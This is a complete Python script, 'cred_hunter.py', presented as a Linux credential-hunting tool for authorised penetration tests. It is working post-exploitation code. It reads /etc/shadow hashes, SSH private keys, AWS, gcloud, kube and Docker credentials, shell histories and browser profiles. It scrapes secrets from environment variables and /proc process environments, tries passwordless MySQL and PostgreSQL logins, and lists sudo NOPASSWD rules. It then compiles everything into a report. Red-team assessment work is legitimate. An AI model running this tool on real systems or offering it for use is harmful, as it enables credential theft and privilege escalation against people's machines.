#!/usr/bin/env python3
"""
cred_hunter.py - Linux Credential Hunter
For authorized penetration testing and red team assessments only.

Usage:
    python3 cred_hunter.py [OPTIONS]
    sudo python3 cred_hunter.py [OPTIONS]   # more coverage

Options:
    --output FILE       Write results to file (default: stdout)
    --format FORMAT     Output format: text, json, markdown (default: text)
    --fast              Skip slow recursive searches
    --no-color          Disable coloured output
"""

import os
import re
import sys
import json
import stat
import pwd
import argparse
import subprocess
from pathlib import Path
from datetime import datetime
from collections import defaultdict

# ── Colour helpers ────────────────────────────────────────────────────────────
USE_COLOR = True

def c(text, code): return f"\033[{code}m{text}\033[0m" if USE_COLOR else text
RED    = lambda t: c(t, "91")
GREEN  = lambda t: c(t, "92")
YELLOW = lambda t: c(t, "93")
CYAN   = lambda t: c(t, "96")
BOLD   = lambda t: c(t, "1")
DIM    = lambda t: c(t, "2")

IS_ROOT = os.getuid() == 0

# ── Regex patterns ─────────────────────────────────────────────────────────────
PATTERNS = {
    "Generic Password":     re.compile(r'(?i)pass(?:word|wd|phrase)?\s*[=:]\s*["\']?([^\s"\']{4,})'),
    "Generic Secret":       re.compile(r'(?i)secret\s*[=:]\s*["\']?([^\s"\']{4,})'),
    "API Key":              re.compile(r'(?i)(?:api[_-]?key|apikey)\s*[=:]\s*["\']?([A-Za-z0-9_\-]{16,})'),
    "Token":                re.compile(r'(?i)(?:auth[_-]?token|bearer|access[_-]?token)\s*[=:]\s*["\']?([A-Za-z0-9_\-\.]{16,})'),
    "AWS Access Key":       re.compile(r'(AKIA[0-9A-Z]{16})'),
    "AWS Secret Key":       re.compile(r'(?i)aws[_-]?secret[_-]?(?:access[_-]?)?key\s*[=:]\s*["\']?([A-Za-z0-9/+=]{40})'),
    "Private Key Header":   re.compile(r'-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----'),
    "Connection String":    re.compile(r'(?i)(?:jdbc|mysql|postgresql|mongodb|redis|amqp)://[^\s"\'<>]+'),
    "Basic Auth URL":       re.compile(r'https?://[^:@\s]+:[^@\s]+@[^\s]+'),
    "Hash (bcrypt/sha512)": re.compile(r'(\$(?:1|2[abxy]|5|6)\$[^\s:]{20,})'),
    "Hash (MD5)":           re.compile(r'\b([a-fA-F0-9]{32})\b'),
    "Hash (SHA1)":          re.compile(r'\b([a-fA-F0-9]{40})\b'),
    "Hash (SHA256)":        re.compile(r'\b([a-fA-F0-9]{64})\b'),
}

# ── File targets ───────────────────────────────────────────────────────────────
SPECIFIC_FILES = [
    "/etc/passwd",
    "/etc/group",
    "/etc/fstab",
    "/etc/hosts",
    "/etc/crontab",
    "/etc/environment",
    "/etc/shadow",       # only readable as root, skipped gracefully otherwise
    "/etc/gshadow",
    "/etc/mysql/my.cnf",
    "/etc/mysql/mysql.conf.d/mysqld.cnf",
    "/etc/redis/redis.conf",
    "/etc/mongod.conf",
    "/etc/apache2/htpasswd",
    "/etc/nginx/.htpasswd",
    "/etc/snmp/snmpd.conf",
    "/usr/share/snmp/snmpd.conf",
]

HOME_RELATIVE_FILES = [
    ".bash_history", ".zsh_history", ".sh_history", ".fish_history",
    ".mysql_history", ".psql_history", ".python_history",
    ".netrc", ".pgpass", ".my.cnf", ".git-credentials",
    ".aws/credentials", ".aws/config",
    ".config/gcloud/credentials.db",
    ".config/gcloud/application_default_credentials.json",
    ".kube/config",
    ".ssh/id_rsa", ".ssh/id_ecdsa", ".ssh/id_ed25519",
    ".ssh/config", ".ssh/authorized_keys",
    ".docker/config.json",
    ".npmrc", ".pypirc",
    ".config/pip/pip.conf",
    ".mozilla/firefox",        # recurse
    ".config/chromium",        # recurse
    ".config/google-chrome",   # recurse
]

SEARCH_DIRS = [
    os.path.expanduser("~"),
    "/var/www", "/srv", "/opt",
    "/etc", "/tmp", "/var/backups",
]

SEARCH_EXTENSIONS = {
    ".conf", ".cfg", ".config", ".ini", ".env", ".envrc",
    ".yaml", ".yml", ".toml", ".json",
    ".xml", ".properties",
    ".php", ".py", ".rb", ".pl", ".sh", ".bash",
    ".js", ".ts", ".java", ".go", ".cs",
    ".txt", ".log", ".bak", ".old", ".orig", ".backup",
    ".sql", ".dump",
    ".key", ".pem", ".crt", ".p12", ".pfx",
}

SKIP_DIRS = {
    "/proc", "/sys", "/dev", "/run", "/snap",
    "/usr/lib", "/usr/share/doc", "/usr/share/man",
    "/lib", "/lib64", "/boot",
}

MAX_FILE_SIZE = 5 * 1024 * 1024  # 5 MB

# ── Results store ──────────────────────────────────────────────────────────────
results = defaultdict(list)
skipped = []

def add_result(category, source, detail, severity="medium"):
    results[category].append({
        "source":   source,
        "detail":   detail,
        "severity": severity,
        "ts":       datetime.now().isoformat(),
    })

def add_skip(path, reason="Permission denied"):
    skipped.append((str(path), reason))

# ── Helpers ────────────────────────────────────────────────────────────────────
def readable(path):
    try:
        return os.access(path, os.R_OK) and os.path.isfile(path)
    except Exception:
        return False

def read_file(path, max_bytes=MAX_FILE_SIZE):
    try:
        with open(path, "rb") as f:
            raw = f.read(max_bytes)
        return raw.decode("utf-8", errors="ignore")
    except PermissionError:
        add_skip(path)
        return None
    except Exception:
        return None

def run(cmd, timeout=10):
    try:
        return subprocess.check_output(
            cmd, shell=True, stderr=subprocess.DEVNULL, timeout=timeout
        ).decode(errors="ignore")
    except Exception:
        return ""

def safe_iterdir(path):
    """Yield entries, silently skipping on permission errors."""
    try:
        yield from Path(path).iterdir()
    except PermissionError:
        add_skip(path)
    except Exception:
        pass

def safe_rglob(path, pattern="*"):
    """Recursively glob, skipping unreadable dirs."""
    try:
        for entry in Path(path).rglob(pattern):
            yield entry
    except PermissionError:
        add_skip(path)
    except Exception:
        pass

def banner():
    print(BOLD(CYAN("""
╔══════════════════════════════════════════════╗
║           LINUX CREDENTIAL HUNTER           ║
║      For authorised pentest use only        ║
╚══════════════════════════════════════════════╝
""")))
    user = pwd.getpwuid(os.getuid()).pw_name
    print(f"  Started : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"  User    : {user} (uid={os.getuid()})")
    print(f"  Host    : {run('hostname').strip()}")
    if not IS_ROOT:
        print(YELLOW("  [!] Running as non-root — some checks limited. Re-run with sudo for full coverage."))
    print()

# ── Check sections ─────────────────────────────────────────────────────────────

def check_specific_files():
    print(BOLD("[*] Checking specific high-value files..."))
    for path in SPECIFIC_FILES:
        if not readable(path):
            if os.path.exists(path):
                add_skip(path)
            continue
        content = read_file(path)
        if content is None:
            continue
        if "shadow" in path:
            for line in content.splitlines():
                parts = line.split(":")
                if len(parts) >= 2 and parts[1] not in ("*", "!", "", "x"):
                    add_result("Shadow Hashes", path, f"{parts[0]}:{parts[1]}", "critical")
            continue
        scan_content_for_patterns(path, content)

def check_home_dirs():
    print(BOLD("[*] Checking home directories..."))
    homes = {os.path.expanduser("~")}
    if IS_ROOT:
        try:
            for user in pwd.getpwall():
                if os.path.isdir(user.pw_dir):
                    homes.add(user.pw_dir)
        except Exception:
            pass

    for home in homes:
        for rel in HOME_RELATIVE_FILES:
            full = os.path.join(home, rel)
            if os.path.isdir(full):
                for f in safe_rglob(full):
                    if f.is_file() and readable(str(f)):
                        _check_home_file(str(f))
            else:
                _check_home_file(full)

def _check_home_file(path):
    if not readable(path):
        return
    content = read_file(path)
    if not content:
        return
    if "PRIVATE KEY" in content:
        add_result("Private Key", path,
                   f"Private key material found ({os.path.getsize(path)} bytes)", "critical")
        return
    scan_content_for_patterns(path, content)

def check_env():
    print(BOLD("[*] Checking environment variables..."))
    for k, v in os.environ.items():
        if re.search(r'(?i)(pass|secret|key|token|api|pwd|auth)', k) and v:
            add_result("Environment Variable", "os.environ", f"{k}={v}", "high")

def check_proc_environ():
    print(BOLD("[*] Checking /proc process environments..."))
    own_uid = os.getuid()
    try:
        proc = Path("/proc")
        for pid_dir in proc.iterdir():
            if not pid_dir.name.isdigit():
                continue
            env_file = pid_dir / "environ"
            if not env_file.exists():
                continue
            try:
                if not IS_ROOT and env_file.stat().st_uid != own_uid:
                    continue
            except Exception:
                continue
            content = read_file(str(env_file))
            if not content:
                continue
            for entry in content.split("\x00"):
                if "=" not in entry:
                    continue
                k, _, v = entry.partition("=")
                if re.search(r'(?i)(pass|secret|key|token|api|pwd|auth)', k) and v:
                    add_result("Process Environ", str(env_file),
                               f"PID {pid_dir.name}: {k}={v}", "high")
    except PermissionError:
        add_skip("/proc", "Cannot iterate /proc as non-root")
    except Exception:
        pass

def check_databases():
    print(BOLD("[*] Checking local database credentials..."))
    cur_user = pwd.getpwuid(os.getuid()).pw_name
    for user_flag in ["-u root", f"-u {cur_user}"]:
        out = run(f"mysql {user_flag} --connect-timeout=3 -e 'SELECT user,host FROM mysql.user;' 2>&1")
        if "user" in out.lower() and "error" not in out.lower():
            add_result("MySQL", "mysql CLI",
                       f"Login with no password succeeded ({user_flag})", "critical")

    out = run("psql -U postgres -c '\\du' 2>&1")
    if "postgres" in out.lower() and "error" not in out.lower():
        add_result("PostgreSQL", "psql CLI", "postgres peer auth succeeded", "high")

    for search_dir in [os.path.expanduser("~"), "/var/www", "/opt", "/srv"]:
        if not os.path.isdir(search_dir):
            continue
        for f in safe_rglob(search_dir):
            if f.is_file() and f.suffix in {".db", ".sqlite", ".sqlite3"} and readable(str(f)):
                add_result("SQLite DB", str(f),
                           f"SQLite database ({f.stat().st_size} bytes)", "medium")

def check_sudo():
    print(BOLD("[*] Checking sudo rules..."))
    out = run("sudo -l 2>/dev/null")
    if out.strip():
        for line in out.splitlines():
            if re.search(r'(?i)(nopasswd|all)', line):
                add_result("Sudo NOPASSWD", "sudo -l", line.strip(), "critical")

def check_cron():
    print(BOLD("[*] Checking cron jobs..."))
    # Current user's crontab
    out = run("crontab -l 2>/dev/null")
    if out.strip():
        scan_content_for_patterns("crontab -l (current user)", out)

    cron_paths = [
        "/etc/crontab",
        "/etc/cron.d/",
        "/var/spool/cron/",
        "/var/spool/cron/crontabs/",
    ]
    for p in cron_paths:
        if os.path.isdir(p):
            for f in safe_iterdir(p):
                if f.is_file() and readable(str(f)):
                    content = read_file(str(f))
                    if content:
                        scan_content_for_patterns(str(f), content)
        elif readable(p):
            content = read_file(p)
            if content:
                scan_content_for_patterns(p, content)

def check_network_configs():
    print(BOLD("[*] Checking network/VPN configs..."))
    net_paths = [
        "/etc/openvpn/",
        "/etc/wireguard/",
        "/etc/network/interfaces",
        "/etc/NetworkManager/",
    ]
    for p in net_paths:
        if os.path.isdir(p):
            for f in safe_rglob(p):
                if f.is_file() and readable(str(f)):
                    content = read_file(str(f))
                    if content:
                        scan_content_for_patterns(str(f), content)
        elif readable(p):
            content = read_file(p)
            if content:
                scan_content_for_patterns(p, content)

def check_ssh():
    print(BOLD("[*] Checking SSH configs and known_hosts..."))
    for p in [
        os.path.expanduser("~/.ssh/known_hosts"),
        os.path.expanduser("~/.ssh/config"),
        "/etc/ssh/ssh_known_hosts",
        "/etc/ssh/sshd_config",
    ]:
        if readable(p):
            content = read_file(p)
            if content:
                scan_content_for_patterns(p, content)

def check_docker():
    print(BOLD("[*] Checking Docker credentials..."))
    for p in [os.path.expanduser("~/.docker/config.json"), "/etc/docker/daemon.json"]:
        if readable(p):
            content = read_file(p)
            if content:
                scan_content_for_patterns(p, content)
    out = run("docker ps -q 2>/dev/null")
    for cid in out.splitlines():
        cid = cid.strip()
        if cid:
            inspect = run(f"docker inspect {cid} 2>/dev/null")
            if inspect:
                scan_content_for_patterns(f"docker inspect {cid}", inspect)

def check_git_repos():
    print(BOLD("[*] Checking git repository configs..."))
    for root in [os.path.expanduser("~"), "/var/www", "/opt", "/srv"]:
        if not os.path.isdir(root):
            continue
        for git_dir in safe_rglob(root, ".git"):
            if git_dir.is_dir():
                config = git_dir / "config"
                if readable(str(config)):
                    content = read_file(str(config))
                    if content:
                        scan_content_for_patterns(str(config), content)

def recursive_search():
    print(BOLD("[*] Recursive file content search..."))
    visited  = set()
    own_uid  = os.getuid()

    for base in SEARCH_DIRS:
        if not os.path.isdir(base):
            continue

        def onerror(err):
            add_skip(err.filename)

        for root, dirs, files in os.walk(base, followlinks=False, onerror=onerror):
            pruned = []
            for d in dirs:
                full = os.path.join(root, d)
                if full in SKIP_DIRS:
                    continue
                try:
                    if not os.access(full, os.R_OK | os.X_OK):
                        add_skip(full)
                        continue
                except Exception:
                    continue
                pruned.append(d)
            dirs[:] = pruned

            for fname in files:
                fpath = os.path.join(root, fname)
                if fpath in visited:
                    continue
                visited.add(fpath)
                ext = Path(fname).suffix.lower()
                if ext not in SEARCH_EXTENSIONS and fname not in {
                    ".env", ".envrc", "Makefile", "Dockerfile",
                    "docker-compose.yml", "docker-compose.yaml",
                    "Vagrantfile", ".htpasswd",
                }:
                    continue
                if not readable(fpath):
                    continue
                try:
                    if os.path.getsize(fpath) > MAX_FILE_SIZE:
                        continue
                except Exception:
                    continue
                content = read_file(fpath)
                if content:
                    scan_content_for_patterns(fpath, content)

def scan_content_for_patterns(path, content):
    for pattern_name, pattern in PATTERNS.items():
        for match in pattern.finditer(content):
            lineno  = content[:match.start()].count("\n") + 1
            snippet = match.group(0)[:120]
            sev = (
                "critical" if "Private Key" in pattern_name or "Shadow" in pattern_name
                else "high" if any(x in pattern_name for x in
                                   ("AWS", "Password", "Token", "Connection", "Secret"))
                else "medium"
            )
            add_result(pattern_name, f"{path}:{lineno}", snippet, sev)

# ── Output ─────────────────────────────────────────────────────────────────────

SEV_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
SEV_COLOR = {"critical": RED, "high": YELLOW, "medium": CYAN, "low": DIM, "info": DIM}

def print_results():
    total = sum(len(v) for v in results.values())
    print(f"\n{BOLD('═' * 60)}")
    print(BOLD(f"  RESULTS  —  {total} findings across {len(results)} categories"))
    print(BOLD('═' * 60))

    for category in sorted(results,
            key=lambda cat: min(SEV_ORDER.get(r["severity"], 9) for r in results[cat])):
        items    = results[category]
        worst    = min(SEV_ORDER.get(r["severity"], 9) for r in items)
        worst_nm = [k for k, v in SEV_ORDER.items() if v == worst][0]
        label    = SEV_COLOR.get(worst_nm, DIM)(f"[{worst_nm.upper()}]")
        print(f"\n{BOLD(category)} {label}  ({len(items)} finding{'s' if len(items)>1 else ''})")
        print("─" * 60)
        for item in items[:50]:
            sc = SEV_COLOR.get(item["severity"], DIM)(f"[{item['severity']}]")
            print(f"  {sc} {GREEN(item['source'])}")
            print(f"         {item['detail'][:120]}")
        if len(items) > 50:
            print(DIM(f"  ... and {len(items)-50} more (use --format json/markdown to see all)"))

    if skipped:
        print(f"\n{DIM('─' * 60)}")
        print(DIM(f"  Skipped {len(skipped)} path(s) — permission denied "
                  f"(re-run with sudo for full coverage)"))

def results_to_json():
    return json.dumps({
        "meta": {
            "tool":      "cred_hunter.py",
            "timestamp": datetime.now().isoformat(),
            "user":      pwd.getpwuid(os.getuid()).pw_name,
            "hostname":  run("hostname").strip(),
            "as_root":   IS_ROOT,
        },
        "findings": results,
        "skipped":  skipped,
    }, indent=2, default=str)

def results_to_markdown():
    lines = [
        "# Credential Hunt Report",
        f"**Date:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}  ",
        f"**User:** {pwd.getpwuid(os.getuid()).pw_name}  ",
        f"**Host:** {run('hostname').strip()}  ",
        f"**Root:** {'Yes' if IS_ROOT else 'No'}  ",
        "",
    ]
    for category, items in sorted(results.items(),
            key=lambda kv: min(SEV_ORDER.get(r["severity"], 9) for r in kv[1])):
        lines.append(f"## {category}")
        lines.append(f"*{len(items)} finding(s)*\n")
        lines.append("| Severity | Source | Detail |")
        lines.append("|----------|--------|--------|")
        for item in items:
            lines.append(f"| {item['severity']} | `{item['source']}` | `{item['detail'][:80]}` |")
        lines.append("")
    if skipped:
        lines.append("## Skipped Paths (Permission Denied)")
        for path, reason in skipped:
            lines.append(f"- `{path}` — {reason}")
    return "\n".join(lines)

# ── Main ───────────────────────────────────────────────────────────────────────

def main():
    global USE_COLOR

    parser = argparse.ArgumentParser(description="Linux Credential Hunter")
    parser.add_argument("--output",   "-o", help="Output file path")
    parser.add_argument("--format",   "-f",
                        choices=["text", "json", "markdown"], default="text")
    parser.add_argument("--fast",     action="store_true",
                        help="Skip recursive filesystem search")
    parser.add_argument("--no-color", action="store_true",
                        help="Disable colour output")
    args = parser.parse_args()

    if args.no_color or args.output:
        USE_COLOR = False

    banner()

    check_specific_files()
    check_home_dirs()
    check_env()
    check_proc_environ()
    check_databases()
    check_sudo()
    check_cron()
    check_network_configs()
    check_ssh()
    check_docker()
    check_git_repos()

    if not args.fast:
        recursive_search()
    else:
        print(YELLOW("[!] Skipping recursive search (--fast mode)"))

    if args.format == "json":
        output = results_to_json()
    elif args.format == "markdown":
        output = results_to_markdown()
    else:
        print_results()
        output = None

    if args.output:
        with open(args.output, "w") as f:
            f.write(output if output else results_to_markdown())
        print(f"\n[+] Results written to {args.output}")
    elif output:
        print(output)

    total = sum(len(v) for v in results.values())
    crit  = sum(1 for items in results.values() for r in items if r["severity"] == "critical")
    print(f"\n[+] Done — {total} findings ({crit} critical) | {len(skipped)} paths skipped")

if __name__ == "__main__":
    main()
